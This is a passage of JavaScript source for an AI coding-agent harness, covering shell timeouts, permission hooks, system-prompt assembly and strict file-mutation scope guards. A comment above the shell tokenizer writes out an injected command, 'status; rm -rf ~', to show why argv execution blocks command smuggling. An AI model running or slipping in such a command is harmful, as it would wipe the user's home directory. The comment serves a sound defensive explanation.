    if (t - last < idleMs) continue; // still producing output recently
    if (_killTask(task)) {
      task.status = "reaped";
      task.endedAt = new Date().toISOString();
      task.error = "reaped: idle under memory pressure";
      reaped.push(task.id);
    }
  }
  return reaped;
}

// Foreground (synchronous) run_shell timeout. Configurable per-call via the
// optional `timeout` arg; defaults to 60s and is hard-capped at 10 min so a
// synchronous call can never wedge the loop indefinitely (use run_in_background
// for genuinely long work). Trusted harnesses may set a minimum through the
// parent-process environment so model-generated tool arguments cannot shorten a
// benchmark's platform-neutral execution allowance. The unset path preserves
// the public per-call semantics byte-for-byte.
const DEFAULT_SHELL_TIMEOUT_MS = 60000;
const MAX_SHELL_TIMEOUT_MS = 600000;
export function _resolveShellTimeout(raw, environment = process.env) {
  const configuredMinimum = Number(environment?.CC_RUN_SHELL_MIN_TIMEOUT_MS);
  const minimum =
    Number.isFinite(configuredMinimum) && configuredMinimum > 0
      ? Math.min(Math.floor(configuredMinimum), MAX_SHELL_TIMEOUT_MS)
      : 0;
  if (raw == null) return Math.max(DEFAULT_SHELL_TIMEOUT_MS, minimum);
  const n = Number(raw);
  const requested =
    Number.isFinite(n) && n > 0
      ? Math.min(Math.floor(n), MAX_SHELL_TIMEOUT_MS)
      : DEFAULT_SHELL_TIMEOUT_MS;
  return Math.max(requested, minimum);
}

/**
 * Resolve an interactive permission gate. Gives `PermissionRequest` hooks first
 * say (auto-allow → true without prompting, auto-deny → false without
 * prompting), then falls back to the injected confirmer with the identical
 * arguments the call site would have passed. When no `PermissionRequest` hook
 * matches this is byte-for-byte the previous `confirm(confirmArgs)` call, so
 * every existing permission gate keeps its exact behaviour absent a hook.
 * @returns {Promise<boolean>}
 */
async function requestInteractivePermission(
  name,
  args,
  context,
  cwd,
  confirmArgs,
) {
  if (context.hermeticExecution === true) {
    // The coordinator-owned exact scope is itself the complete mutation
    // authority for this hermetic run. It may authorize a sensitive *allowed*
    // file, but it never authorizes credential reads or any tool outside the
    // exact file-tool ceiling (those were rejected by the pure preflight).
    if (
      context.fileMutationScope != null &&
      GUARDED_FILE_MUTATION_TOOLS.has(name)
    ) {
      return true;
    }
    const confirm = context.permissionConfirm || context.shellConfirm || null;
    return typeof confirm === "function"
      ? Boolean(await confirm(confirmArgs))
      : false;
  }
  if (context.planReadOnlyFenceActive === true) {
    const confirm = context.permissionConfirm || context.shellConfirm || null;
    return typeof confirm === "function"
      ? Boolean(await confirm(confirmArgs))
      : false;
  }
  const hooksV2 = await executeHooksV2Event(
    "PermissionRequest",
    {
      schema_version: 1,
      session_id: context.sessionId || null,
      turn_id: context.turnId || null,
      tool_use_id: context.toolCallId || null,
      tool_name: name,
      raw_tool_name: name,
      tool_input: args,
      input_keys:
        args && typeof args === "object" ? Object.keys(args).sort() : [],
      reason: confirmArgs?.reason || null,
      cwd,
      ...(context.hookTraceId ? { trace_id: context.hookTraceId } : {}),
      ...(context.hookParentId ? { parent_id: context.hookParentId } : {}),
    },
    {
      failClosed: true,
      settingsHooks: context.settingsHooks,
      matchTarget: name,
      cwd,
    },
  );
  if (hooksV2.decision === "allow") return true;
  if (hooksV2.blocked || hooksV2.decision === "block") {
    emitHooksV2Event("PermissionDenied", {
      schema_version: 1,
      session_id: context.sessionId || null,
      turn_id: context.turnId || null,
      tool_use_id: context.toolCallId || null,
      tool_name: name,
      source: "hooks-v2",
    });
    return false;
  }
  const confirm = context.permissionConfirm || context.shellConfirm || null;
  const approved =
    typeof confirm === "function" ? await confirm(confirmArgs) : false;
  if (!approved) {
    emitHooksV2Event("PermissionDenied", {
      schema_version: 1,
      session_id: context.sessionId || null,
      turn_id: context.turnId || null,
      tool_use_id: context.toolCallId || null,
      tool_name: name,
      source: typeof confirm === "function" ? "user" : "no-confirmer",
    });
  }
  return approved;
}

// ─── Tool definitions ────────────────────────────────────────────────────

export const AGENT_TOOLS = getCodingAgentFunctionToolDefinitions();

const STATIC_AGENT_TOOL_NAMES = new Set(listCodingAgentToolNames());

export const AGENT_TOOL_REGISTRY = createLegacyAgentToolRegistry(AGENT_TOOLS);

function mergeToolDefinitions(baseTools = [], extraTools = []) {
  const merged = new Map();

  for (const tool of [...baseTools, ...extraTools]) {
    const name = tool?.function?.name;
    if (!name) continue;
    merged.set(name, tool);
  }

  return Array.from(merged.values());
}

export function getAgentToolDefinitions({
  names = null,
  disabledTools = [],
  extraTools = [],
  exactToolNames = false,
} = {}) {
  // `names` historically selects a built-in tool preset while independently
  // contributed host/MCP tools remain visible. Preserve that top-level behavior
  // for a non-empty preset, but let authority-bearing child contexts opt into an
  // exact all-tool ceiling. An explicit empty array is always deny-all.
  const allowedNames = Array.isArray(names) ? new Set(names) : null;
  const extraToolNames = new Set(
    (Array.isArray(extraTools) ? extraTools : [])
      .map((tool) => tool?.function?.name)
      .filter(Boolean),
  );
  const disabledNames = new Set(
    Array.isArray(disabledTools) ? disabledTools : [],
  );
  const allTools = mergeToolDefinitions(
    AGENT_TOOLS,
    Array.isArray(extraTools) ? extraTools : [],
  );

  return allTools.filter((tool) => {
    const name = tool?.function?.name;
    if (!name) return false;
    const unlistedExtraAllowed =
      allowedNames?.size > 0 &&
      exactToolNames !== true &&
      extraToolNames.has(name);
    if (allowedNames && !allowedNames.has(name) && !unlistedExtraAllowed) {
      return false;
    }
    if (disabledNames.has(name)) return false;
    return true;
  });
}

export function getAgentToolDescriptors(options = {}) {
  const allowedNames = new Set(
    getAgentToolDefinitions(options).map((tool) => tool.function.name),
  );
  return AGENT_TOOL_REGISTRY.list({ enabledOnly: options.enabledOnly }).filter(
    (descriptor) => allowedNames.has(descriptor.name),
  );
}

// ─── Shared skill loader ──────────────────────────────────────────────────

const _defaultSkillLoader = new CLISkillLoader();

/**
 * Re-scan all skill layers (Claude-Code `/reload-skills` parity): revokes this
 * process's Skill execution generation, then drops the default loader cache so
 * newly added/edited SKILL.md dirs are picked up without restarting. Returns
 * the resolved skill count.
 */
export function reloadSkills() {
  _defaultSkillLoader.revokeExecutionAuthorizations({
    message: "Skill execution authorization was revoked by /reload-skills",
    reasonCode: "reload-skills",
  });
  _defaultSkillLoader.clearCache();
  return _defaultSkillLoader.loadAll().length;
}

// ─── Cached environment detection ────────────────────────────────────────

let _cachedPython = null;
let _cachedEnvInfo = null;

const environmentProbeRunner = broker.execFileSync.bind(broker);

export const _environmentProcessDeps = {
  run: environmentProbeRunner,
};

function runEnvironmentProbe(file, args, options = {}) {
  return _environmentProcessDeps.run(file, args, {
    ...options,
    origin: "agent-core:environment-probe",
    policy: "allow",
    scope: "agent-core",
  });
}

/**
 * Get cached Python interpreter info (reuses cli-anything-bridge detection).
 * @returns {{ found: boolean, command?: string, version?: string }}
 */
export function getCachedPython() {
  if (!_cachedPython) {
    _cachedPython = detectPython();
  }
  return _cachedPython;
}

export function _resetCachedPythonForTests() {
  _cachedPython = null;
}

/**
 * Gather environment info (cached once per process).
 * @returns {{ os: string, arch: string, python: string|null, pip: boolean, node: string|null, git: boolean }}
 */
export function getEnvironmentInfo() {
  if (_cachedEnvInfo) return _cachedEnvInfo;

  const py = getCachedPython();

  let pipAvailable = false;
  if (py.found) {
    try {
      runEnvironmentProbe(py.command, ["-m", "pip", "--version"], {
        encoding: "utf-8",
        timeout: 10000,
        stdio: ["pipe", "pipe", "pipe"],
      });
      pipAvailable = true;
    } catch {
      // pip not available
    }
  }

  let nodeVersion = null;
  try {
    nodeVersion = runEnvironmentProbe(process.execPath, ["--version"], {
      encoding: "utf-8",
      timeout: 5000,
    }).trim();
  } catch {
    // Node not available (unlikely since we're running in Node)
  }

  let gitAvailable = false;
  try {
    runEnvironmentProbe("git", ["--version"], {
      encoding: "utf-8",
      timeout: 5000,
      stdio: ["pipe", "pipe", "pipe"],
    });
    gitAvailable = true;
  } catch {
    // git not available
  }

  _cachedEnvInfo = {
    os: process.platform,
    arch: process.arch,
    python: py.found ? `${py.command} (${py.version})` : null,
    pip: pipAvailable,
    node: nodeVersion,
    git: gitAvailable,
  };
  return _cachedEnvInfo;
}

// ─── System prompt ────────────────────────────────────────────────────────

export function getBaseSystemPrompt(cwd) {
  const env = getEnvironmentInfo();
  const envLines = [
    `OS: ${env.os} (${env.arch})`,
    env.python
      ? `Python: ${env.python}${env.pip ? " + pip" : ""}`
      : "Python: not found",
    env.node ? `Node.js: ${env.node}` : "Node.js: not found",
    `Git: ${env.git ? "available" : "not found"}`,
  ];

  return `${DEFAULT_CODING_GUIDANCE}

## Environment
${envLines.join("\n")}

Current working directory: ${cwd || process.cwd()}`;
}

// ─── Persona support ─────────────────────────────────────────────────────

/**
 * Load persona configuration from project config.json.
 *
 * Resolution order (highest priority first):
 *   1. CC_PACK_AUTO_PERSONA env var → config.personas[<env>] if present
 *      (set by `cc pack --project` packed exe at boot, per Phase 3f; the
 *      Phase 3d resolver lives here so packaged products actually activate
 *      their bundled persona at runtime)
 *   2. config.activePersonaName → config.personas[<name>] if present
 *      (set by `cc persona activate <name>`)
 *   3. config.persona (the legacy inline single-persona shape; still the
 *      common case for projects created via `cc init`)
 *
 * @param {string} cwd - working directory
 * @returns {object|null} persona object or null
 */
function _loadProjectPersona(cwd) {
  try {
    const projectRoot = findProjectRoot(cwd || process.cwd());
    if (!projectRoot) return null;
    const config = loadProjectConfig(projectRoot);
    if (!config) return null;
    const personas =
      config.personas && typeof config.personas === "object"
        ? config.personas
        : null;
    const envName = process.env.CC_PACK_AUTO_PERSONA;
    if (envName && personas && personas[envName]) {
      return personas[envName];
    }
    const activeName = config.activePersonaName;
    if (activeName && personas && personas[activeName]) {
      return personas[activeName];
    }
    return config.persona || null;
  } catch {
    return null;
  }
}

/**
 * Build a persona-specific system prompt
 * @param {object} persona - persona configuration
 * @param {string[]} envLines - environment info lines
 * @param {string} cwd - working directory
 * @returns {string}
 */
function _buildPersonaPrompt(persona, envLines, cwd) {
  const lines = [];
  lines.push(`You are ${persona.name || "AI Assistant"}.`);
  if (persona.role) {
    lines.push("");
    lines.push(persona.role);
  }
  if (persona.behaviors?.length > 0) {
    lines.push("");
    lines.push("Key behaviors:");
    for (const b of persona.behaviors) {
      lines.push(`- ${b}`);
    }
  }
  lines.push("");
  lines.push(
    "Use only tools offered in this request and respect the user's scope and approval requirements. Report any unavailable operations.",
  );
  if (persona.toolsPriority?.length > 0) {
    lines.push(`\nPreferred tools: ${persona.toolsPriority.join(", ")}`);
  }
  lines.push(`\n## Environment\n${envLines.join("\n")}`);
  lines.push(`\nCurrent working directory: ${cwd || process.cwd()}`);
  return lines.join("\n");
}

/**
 * Build the full system prompt with persona, rules.md, and auto-activated persona skills.
 * Single entry point used by both agent-repl and ws-session-manager.
 *
 * Priority order:
 *  1. config.json persona → replaces base system prompt
 *  2. Auto-activated persona skills → appended
 *  3. rules.md → appended
 *  4. Default hardcoded prompt → fallback when no persona
 *
 * @param {string} [cwd] - working directory
 * @param {object} [opts]
 * @param {string[]} [opts.additionalDirectories] - extra workspace roots
 *   (absolute paths) the agent may read/search/edit beyond `cwd`.
 * @returns {string} complete system prompt
 */
export function buildSystemPrompt(cwd, opts = {}) {
  const dir = cwd || process.cwd();

  // Check for project persona
  const persona = _loadProjectPersona(dir);
  let prompt;
  if (persona) {
    const env = getEnvironmentInfo();
    const envLines = [
      `OS: ${env.os} (${env.arch})`,
      env.python
        ? `Python: ${env.python}${env.pip ? " + pip" : ""}`
        : "Python: not found",
      env.node ? `Node.js: ${env.node}` : "Node.js: not found",
      `Git: ${env.git ? "available" : "not found"}`,
    ];
    prompt = _buildPersonaPrompt(persona, envLines, dir);
  } else {
    prompt = getBaseSystemPrompt(dir);
  }

  // Append auto-activated persona skills
  try {
    const loader =
      opts.skillLoader ||
      new CLISkillLoader(captureSkillRuntimeDependencies(opts));
    const personaSkills = loader.getAutoActivatedPersonas({
      sessionId: opts.sessionId,
      turnId: opts.turnId,
      loadedBecause: "persona_auto",
    });
    // Re-admit custom/injected loader output at the final model boundary. Do
    // the complete aggregate pass before appending anything so an oversized
    // later persona cannot leave an earlier partial projection in the prompt.
    const limits = resolveSkillLimits(loader.getLimits?.());
    const promptBudget = { limits, bytes: 0, tokens: 0 };
    const personaProjections = [];
    for (const personaSkill of personaSkills) {
      const displayName =
        typeof personaSkill?.displayName === "string"
          ? personaSkill.displayName
          : typeof personaSkill?.id === "string"
            ? personaSkill.id
            : "Skill";
      const body = personaSkill?.body;
      admitSkillPrompt(body, limits);
      if (!body.trim()) continue;
      const projection = `\n\n## Persona: ${displayName}\n${body}`;
      debitSkillPromptBudget(
        promptBudget,
        admitSkillPrompt(projection, limits),
      );
      personaProjections.push(projection);
    }
    if (typeof opts.onSkillsLoaded === "function") {
      opts.onSkillsLoaded(personaSkills, loader.getCacheLedger());
    }
    for (const projection of personaProjections) {
      prompt += projection;
    }
  } catch {
    // Non-critical — skill loader may not be available
  }

  // Append rules.md — unless the caller opted into a lean/off prompt. `rules.md`
  // is coding-convention DETAIL (the entry cc.md/CLAUDE.md references it), so it
  // is shed both when project memory is fully off (`--no-project-memory` →
  // projectMemory === false) AND in entry-only lean mode (projectMemory ===
  // "lean", or the env signal CC_PROJECT_MEMORY=lean when no explicit value is
  // threaded). NOTE: legacy `CC_PROJECT_MEMORY=0` intentionally still KEEPS
  // rules.md (its long-standing contract only dropped the instruction block) —
  // so we only honor the "lean" env here, never "0".
  const _pm = opts.projectMemory;
  const _envLean =
    process.env.CC_PROJECT_MEMORY === "lean" ||
    process.env.CC_PROJECT_MEMORY === "entry";
  const _dropRules =
    _pm === false ||
    _pm === "lean" ||
    _pm === "entry" ||
    (_pm == null && _envLean);
  if (!_dropRules) {
    try {
      const projectRoot = findProjectRoot(dir);
      if (projectRoot) {
        const rulesPath = path.join(projectRoot, ".chainlesschain", "rules.md");
        if (fs.existsSync(rulesPath)) {
          const content = fs.readFileSync(rulesPath, "utf-8");
          if (content.trim()) {
            prompt += `\n\n## Project Rules\n${content}`;
          }
        }
      }
    } catch {
      // Non-critical
    }
  }

  // Advertise extra workspace roots (--add-dir) so the model knows it may
  // reach beyond cwd and which absolute paths to use.
  const extraDirs = Array.isArray(opts.additionalDirectories)
    ? opts.additionalDirectories.filter(Boolean)
    : [];
  if (extraDirs.length > 0) {
    prompt +=
      `\n\n## Additional working directories\n` +
      `For permitted operations beyond the current working directory, use absolute paths under these roots:\n` +
      extraDirs.map((d) => `- ${d}`).join("\n");
  }

  // Advertise user-defined slash commands (.claude/commands/*.md etc.) so the
  // model knows which prompt macros it can run via the slash_command tool.
  try {
    const macros = discoverCommands(dir);
    if (macros.length > 0) {
      prompt +=
        `\n\n## Available slash commands\n` +
        `These are reusable prompt macros the user has defined. If the slash_command tool is offered, use it (e.g. {"command":"/${macros[0].name}"}) when it ` +
        `fits the task; the tool returns the command's expanded instructions ` +
        `for you to carry out.\n` +
        macros
          .map(
            (m) =>
              `- /${m.name}` +
              (m.argumentHint ? ` ${m.argumentHint}` : "") +
              (m.description ? ` — ${m.description}` : ""),
          )
          .join("\n");
    }
  } catch {
    // Non-critical — command discovery failure must not break the prompt.
  }

  return prompt;
}

// ─── Tool execution ──────────────────────────────────────────────────────

/** The file-mutating tools whose `ask` can be reviewed as an IDE diff. */
const IDE_DIFF_EDIT_TOOLS = new Set([
  "write_file",
  "edit_file",
  "edit_file_hashed",
  "delete_file",
  "move_file",
]);
const GUARDED_FILE_MUTATION_TOOLS = new Set([
  ...IDE_DIFF_EDIT_TOOLS,
  "notebook_edit",
]);
const EXACT_FILE_MUTATION_SCOPE_TOOL_NAMES = new Set([
  "read_file",
  "search_files",
  "list_dir",
  "write_file",
  "edit_file",
  "edit_file_hashed",
]);
const EXACT_FILE_MUTATION_OPENED_STATE_FIELDS = Object.freeze([
  "mode",
  "nlink",
  "size",
  "mtimeNs",
  "ctimeNs",
]);
const EXACT_FILE_MUTATION_RENAME_STABLE_STATE_FIELDS = Object.freeze([
  "mode",
  "nlink",
  "size",
  "mtimeNs",
]);
const WINDOWS_FILE_REPLACE_RETRY_MS = [25, 75, 200, 500, 1000];
const WINDOWS_FILE_REPLACE_LOCK_ERRORS = new Set(["EPERM", "EACCES", "EBUSY"]);
const NORMALIZED_EXACT_FILE_MUTATION_SCOPES = new WeakSet();
const EXACT_FILE_MUTATION_SCOPE_STATES = new WeakMap();
const WINDOWS_RESERVED_PATH_SEGMENT =
  /^(?:con|prn|aux|nul|com[1-9]|lpt[1-9])(?:\..*)?$/iu;

function sameCanonicalPath(left, right) {
  return (
    typeof left === "string" &&
    typeof right === "string" &&
    path.relative(left, right) === "" &&
    path.relative(right, left) === ""
  );
}

function exactRepoRelativeFilePath(value) {
  const segments = typeof value === "string" ? value.split("/") : [];
  if (
    typeof value !== "string" ||
    value.length === 0 ||
    value.includes("\0") ||
    value.includes("\\") ||
    path.posix.isAbsolute(value) ||
    /^[A-Za-z]:/u.test(value) ||
    path.posix.normalize(value) !== value ||
    value === "." ||
    value === ".." ||
    value.startsWith("../") ||
    segments.some(
      (segment) =>
        segment === "" ||
        segment === "." ||
        segment === ".." ||
        /[<>:"|?*]/u.test(segment) ||
        [...segment].some((character) => character.charCodeAt(0) <= 0x1f) ||
        /[ .]$/u.test(segment) ||
        WINDOWS_RESERVED_PATH_SEGMENT.test(segment),
    )
  ) {
    throw new Error(
      "path must be one portable canonical repo-relative file path",
    );
  }
  return value;
}

function canonicalRealpath(candidate) {
  const realpath = fs.realpathSync.native || fs.realpathSync;
  return path.resolve(realpath(candidate));
}

function filesystemIdentity(stats) {
  const mtimeNs =
    stats.mtimeNs != null
      ? String(stats.mtimeNs)
      : String(Math.trunc(Number(stats.mtimeMs) * 1_000_000));
  return Object.freeze({
    dev: String(stats.dev),
    ino: String(stats.ino),
    type: stats.isFile() ? "file" : stats.isDirectory() ? "directory" : "other",
    nlink: String(stats.nlink),
    size: String(stats.size),
    mtimeNs,
  });
}

function sameFilesystemObjectIdentity(left, right) {
  return Boolean(
    left &&
    right &&
    left.dev === right.dev &&
    left.ino === right.ino &&
    left.type === right.type,
  );
}

function sameFilesystemIdentity(left, right, { content = false } = {}) {
  return Boolean(
    sameFilesystemObjectIdentity(left, right) &&
    left.nlink === right.nlink &&
    (!content || (left.size === right.size && left.mtimeNs === right.mtimeNs)),
  );
}

function lstatIdentity(candidate) {
  const stats = fs.lstatSync(candidate, { bigint: true });
  if (stats.isSymbolicLink()) {
    throw new Error(`filesystem alias is not allowed: ${candidate}`);
  }
  return { stats, identity: filesystemIdentity(stats) };
}

function exactBindingState(canonicalRoot, relativePath, absolutePath) {
  const ancestors = [];
  let current = canonicalRoot;
  const root = lstatIdentity(current);
  if (!root.stats.isDirectory()) {
    throw new Error("mutation scope worktree root must be a directory");
  }
  ancestors.push(Object.freeze({ path: current, identity: root.identity }));
  const segments = relativePath.split("/");
  for (const segment of segments.slice(0, -1)) {
    current = path.join(current, segment);
    const ancestor = lstatIdentity(current);
    if (!ancestor.stats.isDirectory()) {
      throw new Error(`mutation scope parent is not a directory: ${current}`);
    }
    ancestors.push(
      Object.freeze({ path: current, identity: ancestor.identity }),
    );
  }
  const target = lstatIdentity(absolutePath);
  if (!target.stats.isFile()) {
    throw new Error(
      `mutation scope target must be an existing regular file: ${relativePath}`,
    );
  }
  if (target.stats.nlink !== 1n) {
    throw new Error(
      `mutation scope target must not have hard links: ${relativePath}`,
    );
  }
  return {
    ancestors: Object.freeze(ancestors),
    fileIdentity: target.identity,
  };
}

function verifyExactScopeAncestors(state) {
  for (const ancestor of state.ancestors) {
    const current = lstatIdentity(ancestor.path);
    // Directory link counts are not portable identity fields. APFS counts all
    // directory entries, so creating our own staging file legitimately changes
    // nlink. Device + inode + directory type still fail closed on replacement.
    if (
      !current.stats.isDirectory() ||
      !sameFilesystemObjectIdentity(current.identity, ancestor.identity)
    ) {
      throw new Error(
        `mutation scope ancestor changed identity: ${ancestor.path}`,
      );
    }
  }
}

function verifyExactBindingState(scope, binding) {
  const state = EXACT_FILE_MUTATION_SCOPE_STATES.get(scope)?.get(
    binding.relativePath,
  );
  if (!state) {
    throw new Error("mutation scope identity state is unavailable");
  }
  verifyExactScopeAncestors(state);
  const current = lstatIdentity(binding.absolutePath);
  if (
    !current.stats.isFile() ||
    current.stats.nlink !== 1n ||
    !sameFilesystemIdentity(current.identity, state.fileIdentity, {
      content: true,
    })
  ) {
    throw new Error(
      `mutation scope file changed identity or content: ${binding.relativePath}`,
    );
  }
  return state;
}

/**
 * Bind an exact mutation scope to one canonical worktree and a fixed set of
 * repo-relative file identities. This is intentionally stricter than the
 * general workspace guard: aliases through symlinks/junctions are rejected,
 * even when they resolve to another location inside the same worktree.
 */
export function normalizeExactFileMutationScope(
  scope,
  { cwd = process.cwd() } = {},
) {
  if (scope == null) return null;
  if (NORMALIZED_EXACT_FILE_MUTATION_SCOPES.has(scope)) {
    const canonicalCwd = canonicalRealpath(cwd);
    if (!sameCanonicalPath(canonicalCwd, scope.worktreeRoot)) {
      throw new Error("mutation scope worktree does not match the run cwd");
    }
    return scope;
  }
  if (
    !scope ||
    typeof scope !== "object" ||
    Array.isArray(scope) ||
    scope.exact !== true
  ) {
    throw new Error("mutation scope must be an exact object");
  }
  if (
    typeof scope.worktreeRoot !== "string" ||
    scope.worktreeRoot.length === 0 ||
    scope.worktreeRoot.includes("\0") ||
    !path.isAbsolute(scope.worktreeRoot) ||
    path.normalize(scope.worktreeRoot) !== scope.worktreeRoot
  ) {
    throw new Error(
      "mutation scope worktree root must be canonical and absolute",
    );
  }
  const canonicalRoot = canonicalRealpath(scope.worktreeRoot);
  if (!sameCanonicalPath(canonicalRoot, scope.worktreeRoot)) {
    throw new Error("mutation scope worktree root must be its real path");
  }
  if (!fs.statSync(canonicalRoot).isDirectory()) {
    throw new Error("mutation scope worktree root must be a directory");
  }
  const canonicalCwd = canonicalRealpath(cwd);
  if (!sameCanonicalPath(canonicalCwd, canonicalRoot)) {
    throw new Error("mutation scope worktree does not match the run cwd");
  }
  if (!Array.isArray(scope.allowedPaths) || scope.allowedPaths.length === 0) {
    throw new Error("mutation scope requires at least one allowed path");
  }

  const allowedPaths = scope.allowedPaths.map(exactRepoRelativeFilePath);
  if (new Set(allowedPaths).size !== allowedPaths.length) {
    throw new Error("mutation scope allowed paths must be unique");
  }
  const bindings = allowedPaths.map((relativePath) => {
    const absolutePath = path.resolve(
      canonicalRoot,
      ...relativePath.split("/"),
    );
    const verdict = resolveSandboxPolicyPath(relativePath, {
      access: "write",
      cwd: canonicalRoot,
      workspaceRoots: [canonicalRoot],
      sandbox: null,
    });
    if (!verdict.ok) {
      throw new Error(
        `mutation scope path "${relativePath}" is unsafe: ${verdict.error}`,
      );
    }
    if (
      !sameCanonicalPath(verdict.path, absolutePath) ||
      !sameCanonicalPath(verdict.canonicalPath, absolutePath)
    ) {
      throw new Error(
        `mutation scope path "${relativePath}" traverses a filesystem alias`,
      );
    }
    if (!fs.existsSync(absolutePath)) {
      throw new Error(
        `mutation scope target must already exist: ${relativePath}`,
      );
    }
    return Object.freeze({
      relativePath,
      absolutePath,
      canonicalPath: verdict.canonicalPath,
    });
  });
  const normalized = Object.freeze({
    exact: true,
    worktreeRoot: canonicalRoot,
    allowedPaths: Object.freeze([...allowedPaths]),
    bindings: Object.freeze(bindings),
  });
  NORMALIZED_EXACT_FILE_MUTATION_SCOPES.add(normalized);
  EXACT_FILE_MUTATION_SCOPE_STATES.set(
    normalized,
    new Map(
      bindings.map((binding) => [
        binding.relativePath,
        exactBindingState(
          canonicalRoot,
          binding.relativePath,
          binding.absolutePath,
        ),
      ]),
    ),
  );
  return normalized;
}

function agentFileToolPathRequests(name, args = {}, workspaceRoots = []) {
  const one = (argument, access) =>
    typeof args[argument] === "string" && args[argument].length > 0
      ? [{ argument, path: args[argument], access }]
      : [];
  switch (name) {
    case "read_file":
      return one("path", "read");
    case "write_file":
    case "edit_file":
    case "edit_file_hashed":
    case "delete_file":
    case "notebook_edit":
      return one("path", "write");
    case "move_file":
      return [...one("path", "write"), ...one("target_path", "write")];
    case "list_dir":
      return [
        {
          argument: "path",
          path:
            typeof args.path === "string" && args.path.length > 0
              ? args.path
              : ".",
          access: "read",
        },
      ];
    case "search_files":
      if (typeof args.path === "string" && args.path.length > 0)
        return one("path", "read");
      return typeof args.directory === "string" && args.directory.length > 0
        ? [
            {
              argument: "directory",
              path: args.directory,
              access: "read",
            },
          ]
        : workspaceRoots.map((root) => ({
            argument: "directory",
            path: root,
            access: "read",
          }));
    case "code_intelligence":
      return args.action === "workspace_symbols"
        ? workspaceRoots.map((root) => ({
            argument: "file",
            path: root,
            access: "read",
          }))
        : one("file", "read");
    case "publish_artifact":
      return one("path", "read");
    default:
      return [];
  }
}

function guardAgentFileToolPaths(name, args, context, cwd) {
  const workspaceRoots = workspaceRootsFor(cwd, context.additionalDirectories);
  const requests = agentFileToolPathRequests(name, args || {}, workspaceRoots);
  for (const request of requests) {
    const verdict = resolveSandboxPolicyPath(request.path, {
      access: request.access,
      cwd,
      workspaceRoots,
      sandbox: context.sandbox || null,
    });
    if (!verdict.ok) return workspacePathDenial(name, request, verdict);
  }
  return null;
}

function workspacePathDenial(name, request, verdict) {
  return {
    error:
      `[Workspace Path Guard] ${name}.${request.argument} ` +
      `"${request.path}" was blocked: ${verdict.error}.`,
    policy: {
      decision: "deny",
      via: "workspace-path-guard",
      reason: verdict.reason,
      access: request.access,
    },
  };
}

function fileMutationPaths(name, args = {}) {
  return [
    args.path,
    ...(name === "move_file" ? [args.target_path] : []),
  ].filter(Boolean);
}

function guardExactFileMutationScope(name, args, context, cwd) {
  if (context.fileMutationScope == null) {
    return null;
  }

  if (!EXACT_FILE_MUTATION_SCOPE_TOOL_NAMES.has(name)) {
    return {
      error: `[File Mutation Scope] Tool "${name}" is outside the hermetic file-tool ceiling.`,
      policy: {
        decision: "deny",
        via: "exact-file-mutation-scope",
        reason: "tool-not-allowed",
      },
    };
  }
  if (!GUARDED_FILE_MUTATION_TOOLS.has(name)) return null;

  let scope;
  try {
    scope = normalizeExactFileMutationScope(context.fileMutationScope, { cwd });
  } catch (error) {
    return {
      error: `[File Mutation Scope] Invalid exact scope: ${error.message}.`,
      policy: {
        decision: "deny",
        via: "exact-file-mutation-scope",
        reason: "invalid-scope",
      },
    };
  }

  const requestedPaths = fileMutationPaths(name, args);
  if (requestedPaths.length === 0) {
    return {
      error: `[File Mutation Scope] ${name} did not provide a mutation path.`,
      policy: {
        decision: "deny",
        via: "exact-file-mutation-scope",
        reason: "invalid-path",
      },
    };
  }

  for (const requestedPath of requestedPaths) {
    let relativePath;
    try {
      relativePath = exactRepoRelativeFilePath(requestedPath);
    } catch (error) {
      return {
        error:
          `[File Mutation Scope] ${name} path "${requestedPath}" was blocked: ` +
          `${error.message}.`,
        policy: {
          decision: "deny",
          via: "exact-file-mutation-scope",
          reason: "non-canonical-path",
        },
      };
    }
    const binding = scope.bindings.find(
      (candidate) => candidate.relativePath === relativePath,
    );
    if (!binding) {
      return {
        error: `[File Mutation Scope] ${name} path "${requestedPath}" is not in the exact allowed file set.`,
        policy: {
          decision: "deny",
          via: "exact-file-mutation-scope",
          reason: "path-not-allowed",
        },
      };
    }
    const verdict = resolveSandboxPolicyPath(relativePath, {
      access: "write",
      cwd: scope.worktreeRoot,
      workspaceRoots: [scope.worktreeRoot],
      sandbox: null,
    });
    if (
      !verdict.ok ||
      !sameCanonicalPath(verdict.path, binding.absolutePath) ||
      !sameCanonicalPath(verdict.canonicalPath, binding.canonicalPath) ||
      !sameCanonicalPath(verdict.canonicalPath, binding.absolutePath)
    ) {
      return {
        error: `[File Mutation Scope] ${name} path "${requestedPath}" changed physical identity or escaped its exact binding.`,
        policy: {
          decision: "deny",
          via: "exact-file-mutation-scope",
          reason: verdict.ok ? "path-identity-changed" : verdict.reason,
        },
      };
    }
    try {
      verifyExactBindingState(scope, binding);
    } catch (error) {
      return {
        error: `[File Mutation Scope] ${name} path "${requestedPath}" was blocked: ${error.message}.`,
        policy: {
          decision: "deny",
          via: "exact-file-mutation-scope",
          reason: "path-identity-changed",
        },
      };
    }
  }
  return null;
}

export function preflightToolExecutionAuthority(name, args, context = {}) {
  const cwd = context.cwd || process.cwd();
  if (
    Array.isArray(context.effectiveAllowedToolNames) &&
    !context.effectiveAllowedToolNames.includes(name)
  ) {
    return {
      error: `[Tool Capability] Tool "${name}" is outside this run's effective tool set.`,
      policy: { decision: "blocked", via: "effective-tool-set" },
    };
  }
  if (
    !(name === "git" && isReadOnlyGitCommand(args?.command)) &&
    context.planManager?.allowsApprovedToolArgs?.(name, args) === false
  ) {
    return {
      error: `[Plan Execution Lock] Tool "${name}" with these arguments does not match the next approved plan item. Request a plan revision before making this change.`,
      code: "CC_PLAN_TOOL_ARGS_NOT_APPROVED",
      policy: { decision: "blocked", via: "plan-execution-lock" },
    };
  }
  return guardExactFileMutationScope(name, args, context, cwd);
}

/**
 * Quote-aware shell tokenizer (mirrors gateways/ws `tokenizeCommand`). The `git`
 * tool runs the model-supplied command via argv (spawnSync, NO shell), so a
 * string like `status; rm -rf ~` can't inject a second command through the
 * shell — git just sees `status;` as an unknown subcommand. A quoted arg (e.g.
 * a commit message) keeps its content because quotes are consumed here.
 */
export function tokenizeShellWords(input) {
  const args = [];
  let current = "";
  let inDouble = false;
  let inSingle = false;
  let escape = false;
  for (const ch of String(input || "")) {
    if (escape) {
      current += ch;
      escape = false;
      continue;
    }
    if (ch === "\\" && inDouble) {
      escape = true;
      continue;
    }
    if (ch === '"' && !inSingle) {
      inDouble = !inDouble;
      continue;
    }
    if (ch === "'" && !inDouble) {
      inSingle = !inSingle;
      continue;
    }
    if ((ch === " " || ch === "\t") && !inDouble && !inSingle) {
      if (current.length > 0) {
        args.push(current);
        current = "";
      }
      continue;
    }
    current += ch;
  }
